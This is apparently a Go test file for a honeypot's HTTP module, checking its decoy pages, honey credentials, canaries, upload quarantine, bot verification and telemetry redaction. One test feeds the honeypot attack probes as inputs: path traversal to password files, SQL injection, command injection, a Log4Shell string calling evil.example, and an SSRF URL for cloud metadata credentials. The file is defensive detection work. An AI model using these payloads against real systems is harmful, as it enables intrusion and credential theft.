package httpproto

import (
	"bytes"
	"context"
	"crypto/sha256"
	"crypto/tls"
	"encoding/hex"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/nectar-honeypot/nectar/internal/app"
	"github.com/nectar-honeypot/nectar/internal/classify"
	"github.com/nectar-honeypot/nectar/internal/config"
	"github.com/nectar-honeypot/nectar/internal/core"
	"github.com/nectar-honeypot/nectar/internal/honeycreds"
	"github.com/nectar-honeypot/nectar/internal/identity"
	"github.com/nectar-honeypot/nectar/internal/limits"
	"github.com/nectar-honeypot/nectar/internal/tarpit"
	"github.com/nectar-honeypot/nectar/internal/telemetry"
)

type memSink struct {
	mu     sync.Mutex
	events []telemetry.Event
}

func (s *memSink) Emit(ev telemetry.Event) {
	s.mu.Lock()
	s.events = append(s.events, ev)
	s.mu.Unlock()
}

func (s *memSink) snapshot() []telemetry.Event {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := make([]telemetry.Event, len(s.events))
	copy(out, s.events)
	return out
}

func (s *memSink) reset() {
	s.mu.Lock()
	s.events = nil
	s.mu.Unlock()
}

func newTestFixture(t *testing.T, mc config.ModuleConfig) (*Module, *memSink, *telemetry.Store, *app.Deps) {
	t.Helper()
	dir := t.TempDir()
	cfg := config.Default()
	cfg.DataDir = dir
	cfg.Persona = "ai-cloud-node"
	cfg.Retention.MaxQuarantineMB = 1

	id, err := identity.LoadOrCreate(dir, cfg.Persona, false)
	if err != nil {
		t.Fatalf("LoadOrCreate identity: %v", err)
	}
	seeder := core.NewSeeder([]byte("nectar-http-unit-test-secret-0123456789"), nil)
	eng, err := core.NewEngine(seeder)
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	store, err := telemetry.OpenStore(filepath.Join(dir, "telemetry.db"))
	if err != nil {
		t.Fatalf("OpenStore: %v", err)
	}
	t.Cleanup(func() { _ = store.Close() })

	sink := &memSink{}
	creds := honeycreds.New(seeder, sink, store)
	lim := limits.New(limits.Config{
		MaxConnPerIP:       50,
		MaxConnPerSubnet24: 100,
		GlobalMaxConn:      200,
		MaxLongStreams:     50,
	})
	deps := &app.Deps{
		Cfg:      cfg,
		Identity: id,
		Seeder:   seeder,
		Gen:      eng,
		Sink:     sink,
		Store:    store,
		Creds:    creds,
		Limits:   lim,
		Tarpit:   tarpit.NewController(),
		Tracker:  classify.NewTracker(),
	}
	mod := New(deps, mc).(*Module)
	mod.SetDripEnabled(false)
	return mod, sink, store, deps
}

func doReq(h http.Handler, method, target, remoteIP, ua string, body io.Reader, headers map[string]string) *httptest.ResponseRecorder {
	req := httptest.NewRequest(method, target, body)
	req.RemoteAddr = remoteIP + ":54321"
	if ua != "" {
		req.Header.Set("User-Agent", ua)
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	return rec
}

func TestCanariesAndHeaders(t *testing.T) {
	mod, sink, _, deps := newTestFixture(t, config.ModuleConfig{Enabled: true, SEOWhitelist: true})
	h := mod.Handler()

	// Home page: X-Robots-Tag, Server, hidden aria-hidden link.
	rec := doReq(h, http.MethodGet, "/", "198.51.100.10", "Mozilla/5.0 Chrome/124.0", nil, nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("/ expected 200, got %d", rec.Code)
	}
	if got := rec.Header().Get("X-Robots-Tag"); got != "noindex, nofollow, noarchive" {
		t.Fatalf("expected X-Robots-Tag, got %q", got)
	}
	if got := rec.Header().Get("Server"); got != deps.Identity.NginxVersion {
		t.Fatalf("expected Server %q, got %q", deps.Identity.NginxVersion, got)
	}
	home := rec.Body.String()
	for _, want := range []string{`aria-hidden="true"`, `tabindex="-1"`, `rel="nofollow"`, `style="display:none"`, `href="/internal-docs/`} {
		if !strings.Contains(home, want) {
			t.Fatalf("/ body missing %s", want)
		}
	}

	// /robots.txt
	rec = doReq(h, http.MethodGet, "/robots.txt", "198.51.100.10", "curl/8.0", nil, nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("/robots.txt expected 200, got %d", rec.Code)
	}
	robots := rec.Body.String()
	for _, want := range []string{"Disallow: /internal-docs/", "Disallow: /admin/", "Disallow: /.env", "Disallow: /backup/"} {
		if !strings.Contains(robots, want) {
			t.Fatalf("/robots.txt missing %q", want)
		}
	}

	// /llms.txt
	sink.reset()
	rec = doReq(h, http.MethodGet, "/llms.txt", "198.51.100.10", "GPTBot/1.0", nil, nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("/llms.txt expected 200, got %d", rec.Code)
	}
	llms := rec.Body.String()
	for _, want := range []string{"/internal-docs/", "/swagger.json", "/openapi.yaml"} {
		if !strings.Contains(llms, want) {
			t.Fatalf("/llms.txt missing %q", want)
		}
	}
	foundCanary := false
	for _, ev := range sink.snapshot() {
		if ev.Type == "canary" && ev.Canary == "llms_txt" {
			foundCanary = true
		}
	}
	if !foundCanary {
		t.Fatal("expected canary event for /llms.txt")
	}

	// /sitemap-internal.xml deterministic
	r1 := doReq(h, http.MethodGet, "/sitemap-internal.xml", "198.51.100.10", "ClaudeBot/1.0", nil, nil)
	r2 := doReq(h, http.MethodGet, "/sitemap-internal.xml", "198.51.100.10", "ClaudeBot/1.0", nil, nil)
	if r1.Code != http.StatusOK || !bytes.Equal(r1.Body.Bytes(), r2.Body.Bytes()) {
		t.Fatal("/sitemap-internal.xml not deterministic or non-200")
	}
	if !strings.Contains(r1.Body.String(), "<urlset") || !strings.Contains(r1.Body.String(), "/internal-docs/") {
		t.Fatal("/sitemap-internal.xml missing expected XML content")
	}
}

func TestDotEnvHoneyCredDeterministicAndPersisted(t *testing.T) {
	mod, sink, store, deps := newTestFixture(t, config.ModuleConfig{Enabled: true})
	h := mod.Handler()

	r1 := doReq(h, http.MethodGet, "/.env", "203.0.113.5", "python-requests/2.31", nil, nil)
	r2 := doReq(h, http.MethodGet, "/.env", "203.0.113.5", "python-requests/2.31", nil, nil)

	if r1.Code != http.StatusOK || r2.Code != http.StatusOK {
		t.Fatalf("expected 200 for /.env, got %d / %d", r1.Code, r2.Code)
	}
	if r1.Body.String() != r2.Body.String() {
		t.Fatal("/.env response was not deterministic for repeated request")
	}
	body := r1.Body.String()
	for _, key := range []string{"DB_USER=", "DB_PASSWORD=", "SSH_DEPLOY_USER=", "SSH_DEPLOY_PASS=", "REDIS_PASS="} {
		if !strings.Contains(body, key) {
			t.Fatalf("/.env missing %s", key)
		}
	}

	// Extract issued DB_PASSWORD and verify it exists in honeycreds store and can be verified.
	var user, pass string
	for _, ln := range strings.Split(body, "\n") {
		if strings.HasPrefix(ln, "DB_USER=") {
			user = strings.TrimPrefix(ln, "DB_USER=")
		}
		if strings.HasPrefix(ln, "DB_PASSWORD=") {
			pass = strings.TrimPrefix(ln, "DB_PASSWORD=")
		}
	}
	if user == "" || pass == "" {
		t.Fatalf("failed to parse honey-cred from /.env:\n%s", body)
	}
	if _, ok := deps.Creds.Verify(user, pass); !ok {
		t.Fatalf("honey-cred %q / %q failed Verify", user, pass)
	}
	rec, ok, err := store.LookupCredByPassword(pass)
	if err != nil || !ok || rec.Username != user {
		t.Fatalf("expected honey-cred in store, got ok=%v err=%v rec=%+v", ok, err, rec)
	}

	var sawIssued, sawReq bool
	for _, ev := range sink.snapshot() {
		if ev.Type == "cred_issued" && ev.Protocol == "http" {
			sawIssued = true
		}
		if ev.Type == "request" && ev.Canary == "dotenv" {
			sawReq = true
		}
	}
	if !sawIssued || !sawReq {
		t.Fatalf("expected cred_issued=%v and request=%v in sink", sawIssued, sawReq)
	}
}

func TestPentestDecoyPaths(t *testing.T) {
	mod, _, _, _ := newTestFixture(t, config.ModuleConfig{Enabled: true})
	h := mod.Handler()

	cases := []struct {
		method string
		path   string
		body   string
		want   []string
	}{
		{http.MethodGet, "/.git/config", "", []string{`[remote "origin"]`, "repositoryformatversion"}},
		{http.MethodGet, "/openapi.yaml", "", []string{"openapi:", "/api/v1/secrets"}},
		{http.MethodGet, "/swagger.json", "", []string{`"openapi"`, `"/api/v1/secrets"`}},
		{http.MethodGet, "/graphql", "", []string{`"__schema"`, `"exportSecrets"`}},
		{http.MethodPost, "/graphql", `{"query":"{ __schema { types { name } } }"}`, []string{`"__schema"`, `"ServiceAccount"`, `"VaultSecret"`}},
		{http.MethodGet, "/actuator/env", "", []string{`"propertySources"`, `"DB_PASSWORD"`, `"SSH_DEPLOY_USER"`}},
		{http.MethodGet, "/config.json", "", []string{`"database"`, `"deploy_user"`, `"redis"`}},
		{http.MethodGet, "/backup.sql", "", []string{"CREATE TABLE", "INSERT INTO service_accounts"}},
		{http.MethodGet, "/admin", "", []string{"Admin Console", `aria-hidden="true"`}},
	}

	for _, tc := range cases {
		t.Run(tc.method+"_"+tc.path, func(t *testing.T) {
			var r io.Reader
			if tc.body != "" {
				r = strings.NewReader(tc.body)
			}
			rec := doReq(h, tc.method, tc.path, "198.51.100.77", "nuclei/3.2", r, map[string]string{
				"Content-Type": "application/json",
			})
			if rec.Code != http.StatusOK {
				t.Fatalf("expected 200, got %d", rec.Code)
			}
			if rec.Header().Get("X-Robots-Tag") != "noindex, nofollow, noarchive" {
				t.Fatalf("missing X-Robots-Tag on %s", tc.path)
			}
			out := rec.Body.String()
			for _, w := range tc.want {
				if !strings.Contains(out, w) {
					t.Fatalf("%s missing %q in response", tc.path, w)
				}
			}
			if tc.path == "/graphql" && len(out) < 10000 {
				t.Fatalf("expected large GraphQL introspection schema, got %d bytes", len(out))
			}
		})
	}
}

func TestVulnProbeEmulation(t *testing.T) {
	mod, sink, _, deps := newTestFixture(t, config.ModuleConfig{Enabled: true})
	h := mod.Handler()

	cases := []struct {
		name     string
		target   string
		headers  map[string]string
		wantKind string
		wantBody []string
	}{
		{
			name:     "lfi_passwd",
			target:   "/view?file=..%2f..%2fetc/passwd",
			wantKind: "lfi",
			wantBody: []string{"root:x:0:0:", "svc_"},
		},
		{
			name:     "lfi_shadow",
			target:   "/view?file=../../../../etc/shadow",
			wantKind: "lfi",
			wantBody: []string{"root:$6$", "svc_"},
		},
		{
			name:     "sqli_html",
			target:   "/search?q=%27%20OR%201=1--",
			wantKind: "sqli",
			wantBody: []string{"users", "svc_"},
		},
		{
			name:     "sqli_json",
			target:   "/api/users?id=1%20UNION%20SELECT%20*%20FROM%20users",
			headers:  map[string]string{"Accept": "application/json"},
			wantKind: "sqli",
			wantBody: []string{`"table": "users"`, `"svc_`},
		},
		{
			name:     "rce_cmd",
			target:   "/diag?cmd=id;uname%20-a",
			wantKind: "rce",
			wantBody: []string{deps.Identity.Uname},
		},
		{
			name:     "log4shell_header",
			target:   "/login",
			headers:  map[string]string{"X-Api-Version": "${jndi:ldap://evil.example/a}"},
			wantKind: "log4shell",
			wantBody: []string{"aria-hidden=\"true\""},
		},
		{
			name:     "ssrf_imds",
			target:   "/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
			wantKind: "ssrf",
			wantBody: []string{"AKIA", "SecretAccessKey"},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			sink.reset()
			rec := doReq(h, http.MethodGet, tc.target, "198.51.100.88", "sqlmap/1.8", nil, tc.headers)
			if rec.Code != http.StatusOK {
				t.Fatalf("expected 200, got %d", rec.Code)
			}
			body := rec.Body.String()
			for _, w := range tc.wantBody {
				if !strings.Contains(body, w) {
					t.Fatalf("%s missing %q in body:\n%s", tc.name, w, body)
				}
			}

			var sawProbe, sawSSRFCanary bool
			for _, ev := range sink.snapshot() {
				if ev.Type == "vuln_probe" {
					if kind, _ := ev.Fields["kind"].(string); kind == tc.wantKind {
						sawProbe = true
					}
				}
				if ev.Type == "canary" && ev.Canary == "ssrf_imds" {
					sawSSRFCanary = true
				}
			}
			if !sawProbe {
				t.Fatalf("expected vuln_probe event with kind=%q", tc.wantKind)
			}
			if tc.wantKind == "ssrf" && !sawSSRFCanary {
				t.Fatal("expected canary event for SSRF probe")
			}
		})
	}
}

func TestLabyrinthDeterminismAndSize(t *testing.T) {
	mod, sink, _, _ := newTestFixture(t, config.ModuleConfig{Enabled: true})
	h := mod.Handler()

	paths := []string{
		"/internal-docs/auth/rev-4.2/matrix",
		"/internal-docs/billing/rev-2.1/exceptions?page=3",
		"/docs/ops/rev-1.0/runbook",
		"/unknown/fallback/path/deep",
	}

	for _, p := range paths {
		sink.reset()
		r1 := doReq(h, http.MethodGet, p, "203.0.113.42", "GPTBot/1.0", nil, nil)
		r2 := doReq(h, http.MethodGet, p, "203.0.113.42", "GPTBot/1.0", nil, nil)
		if r1.Code != http.StatusOK || r2.Code != http.StatusOK {
			t.Fatalf("%s expected 200, got %d / %d", p, r1.Code, r2.Code)
		}
		if !bytes.Equal(r1.Body.Bytes(), r2.Body.Bytes()) {
			t.Fatalf("%s not deterministic", p)
		}
		sz := len(r1.Body.Bytes())
		if sz < 40*1024 || sz > 100*1024 {
			t.Fatalf("%s size %d outside [40KB, 100KB]", p, sz)
		}
		if !strings.Contains(r1.Body.String(), `aria-hidden="true"`) {
			t.Fatalf("%s missing aria-hidden canary link", p)
		}
		if r1.Header().Get("X-Robots-Tag") != "noindex, nofollow, noarchive" {
			t.Fatalf("%s missing X-Robots-Tag", p)
		}

		sawReq := false
		for _, ev := range sink.snapshot() {
			if ev.Type == "request" && ev.Tokens.O200k > 0 && ev.Depth > 0 {
				sawReq = true
			}
		}
		if !sawReq {
			t.Fatalf("%s missing request event with tokens and depth", p)
		}
	}
}

func TestUploadQuarantineAndLimit(t *testing.T) {
	mod, sink, _, deps := newTestFixture(t, config.ModuleConfig{Enabled: true})
	h := mod.Handler()

	// 1) Raw PUT upload is quarantined under SHA-256.
	payload := []byte("sample-binary-payload-for-quarantine-test-123456")
	expectedHash := sha256.Sum256(payload)
	hashHex := hex.EncodeToString(expectedHash[:])

	rec := doReq(h, http.MethodPut, "/upload/drop.bin", "198.51.100.55", "curl/8.0", bytes.NewReader(payload), nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("PUT upload expected 200, got %d", rec.Code)
	}
	dst := filepath.Join(deps.Cfg.DataDir, "quarantine", hashHex)
	gotBytes, err := os.ReadFile(dst)
	if err != nil {
		t.Fatalf("expected quarantined file %s: %v", dst, err)
	}
	if !bytes.Equal(gotBytes, payload) {
		t.Fatal("quarantined file contents mismatch")
	}
	if runtime.GOOS != "windows" {
		if info, err := os.Stat(dst); err == nil {
			if info.Mode().Perm() != 0o400 {
				t.Fatalf("expected mode 0400 on Linux, got %o", info.Mode().Perm())
			}
		}
	}

	var sawUpload bool
	for _, ev := range sink.snapshot() {
		if ev.Type == "upload" {
			if ev.Fields["sha256"] == hashHex && ev.Fields["quarantined"] == true {
				sawUpload = true
			}
		}
	}
	if !sawUpload {
		t.Fatal("expected upload event with sha256 and quarantined=true")
	}

	// 2) Multipart POST upload.
	sink.reset()
	var mpBuf bytes.Buffer
	mw := multipart.NewWriter(&mpBuf)
	fw, err := mw.CreateFormFile("file", "agent_script.sh")
	if err != nil {
		t.Fatalf("CreateFormFile: %v", err)
	}
	mpContent := []byte("#!/bin/sh\necho benign test\n")
	_, _ = fw.Write(mpContent)
	_ = mw.Close()

	mpHash := sha256.Sum256(mpContent)
	mpHex := hex.EncodeToString(mpHash[:])
	rec = doReq(h, http.MethodPost, "/api/upload", "198.51.100.55", "python-requests/2.31", &mpBuf, map[string]string{
		"Content-Type": mw.FormDataContentType(),
	})
	if rec.Code != http.StatusOK {
		t.Fatalf("multipart POST expected 200, got %d", rec.Code)
	}
	if _, err := os.Stat(filepath.Join(deps.Cfg.DataDir, "quarantine", mpHex)); err != nil {
		t.Fatalf("expected multipart quarantined file: %v", err)
	}

	// 3) POST to /graphql must NOT quarantine.
	sink.reset()
	gqlBody := []byte(`{"query":"{ __schema { queryType { name } } }"}`)
	gqlHash := sha256.Sum256(gqlBody)
	gqlHex := hex.EncodeToString(gqlHash[:])
	rec = doReq(h, http.MethodPost, "/graphql", "198.51.100.55", "curl/8.0", bytes.NewReader(gqlBody), map[string]string{
		"Content-Type": "application/json",
	})
	if rec.Code != http.StatusOK {
		t.Fatalf("POST /graphql expected 200, got %d", rec.Code)
	}
	if _, err := os.Stat(filepath.Join(deps.Cfg.DataDir, "quarantine", gqlHex)); err == nil {
		t.Fatal("POST /graphql must not be quarantined")
	}

	// 4) Enforce max_quarantine_mb (set to 1 MB in fixture).
	sink.reset()
	bigPayload := bytes.Repeat([]byte("A"), 1<<20+100) // > 1 MiB
	bigHash := sha256.Sum256(bigPayload)
	bigHex := hex.EncodeToString(bigHash[:])
	rec = doReq(h, http.MethodPost, "/upload/too-big.bin", "198.51.100.55", "curl/8.0", bytes.NewReader(bigPayload), nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("big POST expected 200, got %d", rec.Code)
	}
	if _, err := os.Stat(filepath.Join(deps.Cfg.DataDir, "quarantine", bigHex)); err == nil {
		t.Fatal("file exceeding max_quarantine_mb must not be written")
	}
	var sawDropped bool
	for _, ev := range sink.snapshot() {
		if ev.Type == "upload" && ev.Fields["sha256"] == bigHex && ev.Fields["quarantined"] == false {
			sawDropped = true
		}
	}
	if !sawDropped {
		t.Fatal("expected upload event with quarantined=false when quarantine is full")
	}
}

func TestSEOWhitelist(t *testing.T) {
	mod, sink, _, _ := newTestFixture(t, config.ModuleConfig{Enabled: true, SEOWhitelist: true})
	h := mod.Handler()

	// Verified Googlebot IP (66.249.66.1 is in Google's embedded CIDR).
	rec := doReq(h, http.MethodGet, "/", "66.249.66.1", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", nil, nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("verified googlebot expected 200, got %d", rec.Code)
	}
	if rec.Header().Get("X-Robots-Tag") != "" {
		t.Fatalf("verified googlebot should not get X-Robots-Tag, got %q", rec.Header().Get("X-Robots-Tag"))
	}
	if strings.Contains(rec.Body.String(), "aria-hidden") || strings.Contains(rec.Body.String(), "/internal-docs/") {
		t.Fatal("verified googlebot received trap content")
	}

	// Verified Bingbot IP (40.77.167.10).
	rec = doReq(h, http.MethodGet, "/robots.txt", "40.77.167.10", "Mozilla/5.0 (compatible; bingbot/2.0)", nil, nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("verified bingbot expected 200, got %d", rec.Code)
	}
	if strings.Contains(rec.Body.String(), "/internal-docs/") {
		t.Fatal("verified bingbot received trap robots.txt")
	}

	// Spoofed Googlebot UA from non-CIDR IP must get trap content.
	sink.reset()
	rec = doReq(h, http.MethodGet, "/", "203.0.113.99", "Mozilla/5.0 (compatible; Googlebot/2.1)", nil, nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("spoofed googlebot expected 200, got %d", rec.Code)
	}
	if rec.Header().Get("X-Robots-Tag") != "noindex, nofollow, noarchive" {
		t.Fatal("spoofed googlebot missing X-Robots-Tag")
	}
	if !strings.Contains(rec.Body.String(), `aria-hidden="true"`) {
		t.Fatal("spoofed googlebot did not receive trap content")
	}
	var sawSpoofed bool
	for _, ev := range sink.snapshot() {
		if ev.Type == "request" {
			if sp, ok := ev.Fields["spoofed_seo"].(bool); ok && sp {
				sawSpoofed = true
			}
		}
	}
	if !sawSpoofed {
		t.Fatal("expected spoofed_seo=true on event for spoofed Googlebot")
	}
}

func TestTLSStartAndJA4Capture(t *testing.T) {
	mc := config.ModuleConfig{
		Enabled:      true,
		Bind:         "127.0.0.1",
		TLSPorts:     []int{0},
		SEOWhitelist: true,
	}
	mod, sink, _, _ := newTestFixture(t, mc)

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	done := make(chan error, 1)
	go func() {
		done <- mod.Start(ctx)
	}()

	var tlsAddr string
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		addrs := mod.TLSAddrs()
		if len(addrs) > 0 {
			tlsAddr = addrs[0]
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	if tlsAddr == "" {
		t.Fatal("TLS listener did not bind in time")
	}

	client := &http.Client{
		Timeout: 5 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}
	resp, err := client.Get("https://" + tlsAddr + "/.env")
	if err != nil {
		t.Fatalf("HTTPS GET /.env failed: %v", err)
	}
	body, err := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	if err != nil {
		t.Fatalf("read response body: %v", err)
	}
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200, got %d", resp.StatusCode)
	}
	if !strings.Contains(string(body), "DB_PASSWORD=") {
		t.Fatal("TLS /.env missing DB_PASSWORD=")
	}

	var gotJA4 string
	for _, ev := range sink.snapshot() {
		if ev.Type == "request" && ev.Canary == "dotenv" {
			if j, ok := ev.Fields["ja4"].(string); ok {
				gotJA4 = j
			}
		}
	}
	if gotJA4 == "" {
		t.Fatal("expected non-empty JA4 fingerprint captured on TLS request")
	}
	if !strings.HasPrefix(gotJA4, "t1") || strings.Count(gotJA4, "_") != 2 {
		t.Fatalf("unexpected JA4 format: %q", gotJA4)
	}

	cancel()
	select {
	case err := <-done:
		if err != nil {
			t.Fatalf("Start returned error on shutdown: %v", err)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("Start did not shut down promptly after ctx cancellation")
	}
}


func TestHTTPRequestTelemetryCapturesScrapeContextAndRedactsSecrets(t *testing.T) {
	mod, sink, _, _ := newTestFixture(t, config.ModuleConfig{Enabled: true})
	rec := doReq(mod.Handler(), http.MethodGet,
		"/internal-docs/catalog?page=2&sort=recent&token=super-secret",
		"198.51.100.44", "GPTBot/1.0",
		nil, map[string]string{"Referer": "https://example.invalid/start", "Accept": "text/html"})
	if rec.Code != http.StatusOK {
		t.Fatalf("request status=%d", rec.Code)
	}

	var requestEvent *telemetry.Event
	for _, ev := range sink.snapshot() {
		if ev.Type == "request" {
			copy := ev
			requestEvent = &copy
		}
	}
	if requestEvent == nil {
		t.Fatal("expected request telemetry event")
	}
	if got := requestEvent.Fields["query"]; got != "page=2&sort=recent&token=[REDACTED]" {
		t.Fatalf("unexpected redacted query: %#v", got)
	}
	if got := requestEvent.Fields["user_agent"]; got != "GPTBot/1.0" {
		t.Fatalf("unexpected user-agent: %#v", got)
	}
	if got := requestEvent.Fields["referer"]; got != "https://example.invalid/start" {
		t.Fatalf("unexpected referer: %#v", got)
	}
	if strings.Contains(requestEvent.Fields["url"].(string), "super-secret") {
		t.Fatal("sensitive query value leaked into stored URL")
	}
}

func TestGraphQLRequestTelemetryCapturesOperationAndQuery(t *testing.T) {
	mod, sink, _, _ := newTestFixture(t, config.ModuleConfig{Enabled: true})
	body := strings.NewReader(`{"operationName":"ListUsers","query":"query ListUsers { user(password: \"inline-password\", token: \"inline-token\") { id name } }","variables":{"token":"must-not-be-recorded"}}`)
	rec := doReq(mod.Handler(), http.MethodPost, "/graphql", "198.51.100.45", "python-requests/2.31", body,
		map[string]string{"Content-Type": "application/json"})
	if rec.Code != http.StatusOK {
		t.Fatalf("graphql status=%d", rec.Code)
	}
	for _, ev := range sink.snapshot() {
		if ev.Type == "request" && ev.Fields["graphql_operation_name"] == "ListUsers" {
			if ev.Fields["graphql_query"] != "query ListUsers { user(password: \"[REDACTED]\", token: \"[REDACTED]\") { id name } }" {
				t.Fatalf("unexpected GraphQL query: %#v", ev.Fields["graphql_query"])
			}
			if _, leaked := ev.Fields["variables"]; leaked {
				t.Fatal("GraphQL variables must not be stored")
			}
			return
		}
	}
	t.Fatal("expected GraphQL request event with operation details")
}
